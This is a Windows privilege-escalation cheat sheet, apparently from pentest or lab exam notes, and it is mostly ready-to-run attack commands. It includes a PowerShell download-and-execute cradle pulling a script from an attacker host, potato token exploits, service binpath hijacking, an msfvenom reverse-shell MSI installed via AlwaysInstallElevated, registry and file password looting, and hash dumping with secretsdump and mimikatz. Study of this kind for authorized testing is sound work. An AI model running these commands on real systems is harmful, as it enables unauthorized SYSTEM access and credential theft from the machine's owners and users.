# Windows privilege escalation

[← Back to index](../README.md)

> Run winPEAS **and** the manual checks. Three big families: **service misconfigs**, **token/privilege abuse** (potatoes), and **credential looting**. Check [LOLBAS](https://lolbas-project.github.io/) for living-off-the-land binaries.

## Automated enum

```powershell
.\winPEASx64.exe                      # or winPEAS.bat
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://LHOST/PowerUp.ps1'); Invoke-AllChecks"
# Seatbelt.exe -group=all   ;   .\PrivescCheck.ps1
```

## Decision flow

```mermaid
flowchart TD
  A["user shell"] --> B["whoami /priv ; whoami /groups"]
  B --> C{"vector?"}
  C -->|SeImpersonate| P["Potato -> SYSTEM"]
  C -->|service misconfig| S["unquoted path / weak perms / binpath"]
  C -->|AlwaysInstallElevated| M["malicious .msi"]
  C -->|stored creds| R["runas / winrm / loot"]
  C -->|missing patch| K["kernel/CVE exploit"]
  P --> SYS["SYSTEM -> proof.txt"]
  S --> SYS
  M --> SYS
  R --> SYS
  K --> SYS
```

## Manual checklist

```powershell
whoami /priv                 # SeImpersonate/SeAssignPrimaryToken -> Potato; SeBackup/SeRestore/SeDebug -> loot
whoami /groups               # Administrators? Backup Operators? Remote Mgmt Users?
systeminfo                   # OS build/patches -> wes.py / windows-exploit-suggester
hostname ; ipconfig /all
# users & local admins
net user ; net localgroup administrators
# services
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows"   # non-standard paths
# stored creds
cmdkey /list
reg query HKLM /f password /t REG_SZ /s   # registry autologon etc.
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   # DefaultPassword
dir /s /b *.config *.xml *.ini 2>nul | findstr /i "pass"
findstr /si password *.txt *.ini *.config *.xml
# unattended installs
type C:\Windows\Panther\Unattend.xml 2>nul
# scheduled tasks
schtasks /query /fo LIST /v | findstr /i "Task To Run Run As"
```

## Common vectors

### Token impersonation — Potatoes (SeImpersonatePrivilege)
```powershell
# service accounts / IIS / MSSQL usually have SeImpersonate -> SYSTEM
.\PrintSpoofer64.exe -i -c "C:\Windows\Temp\shell.exe"
.\GodPotato -cmd "C:\Windows\Temp\shell.exe"
.\JuicyPotatoNG.exe -t * -p C:\Windows\Temp\shell.exe
```

### Service misconfigurations
```powershell
# weak service binary/permissions -> replace the exe or change binPath
sc qc <service> ; accesschk.exe -uwcqv user <service>
sc config <service> binpath= "C:\Windows\Temp\shell.exe" ; sc stop <service> ; sc start <service>
# unquoted service path with a space + writable intermediate dir:
#   C:\Program Files\My App\svc.exe  -> drop C:\Program.exe  (or "Program Files\My.exe")
# writable service EXE on disk -> overwrite it with your payload, restart service
```

### AlwaysInstallElevated
```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# both == 1  ->  install a malicious MSI as SYSTEM:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=443 -f msi -o x.msi
msiexec /quiet /qn /i C:\Windows\Temp\x.msi
```

### Credentials / runas
```powershell
cmdkey /list                 # saved creds -> runas /savecred /user:admin "cmd /c shell.exe"
# found creds anywhere -> evil-winrm / RunasCs.exe / psexec
runas /user:DOMAIN\admin cmd
```

### Dumping hashes / secrets (once admin/SYSTEM)
```bash
# remotely with creds:
impacket-secretsdump $DOMAIN/$USER:$PASS@$IP
netexec smb $IP -u $USER -p $PASS --sam --lsa
# on-box: reg save hklm\sam sam; reg save hklm\system system  (then secretsdump -sam sam -system system LOCAL)
# mimikatz: sekurlsa::logonpasswords ; lsadump::sam
```

### Kernel / missing-patch exploits
```bash
# systeminfo -> windows-exploit-suggester / wesng:
python wes.py systeminfo.txt
# common: PrintNightmare, CVE-2021-1675; older: MS16-032, MS10-059; run only if misconfigs fail
```

## After SYSTEM
```powershell
type C:\Users\Administrator\Desktop\proof.txt   # screenshot with whoami + ipconfig visible
```
Then loot: `secretsdump`, DPAPI, saved creds, and any domain creds to continue to [Active Directory](../active-directory/ad-enumeration.md).
